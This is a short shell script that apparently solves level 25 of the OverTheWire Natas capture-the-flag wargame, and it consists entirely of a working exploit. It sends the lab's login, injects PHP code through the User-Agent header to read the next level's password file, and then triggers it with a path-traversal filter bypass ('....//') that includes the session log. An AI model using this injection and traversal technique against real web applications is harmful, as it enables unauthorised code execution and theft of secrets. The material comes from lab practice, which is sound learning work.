set -xe

cookie='ave2mo6p776hsc997nc06nkpdu' # put a browser cookie here

curl \
	-u natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws \
	-H 'User-Agent: <?= file_get_contents("/etc/natas_webpass/natas26") ?>' \
	-H "Cookie: PHPSESSID=$cookie"\
	"http://natas25.natas.labs.overthewire.org/?lang=....//....//....//....//....///var/www/natas/natas25/logs/natas25_$cookie.log"
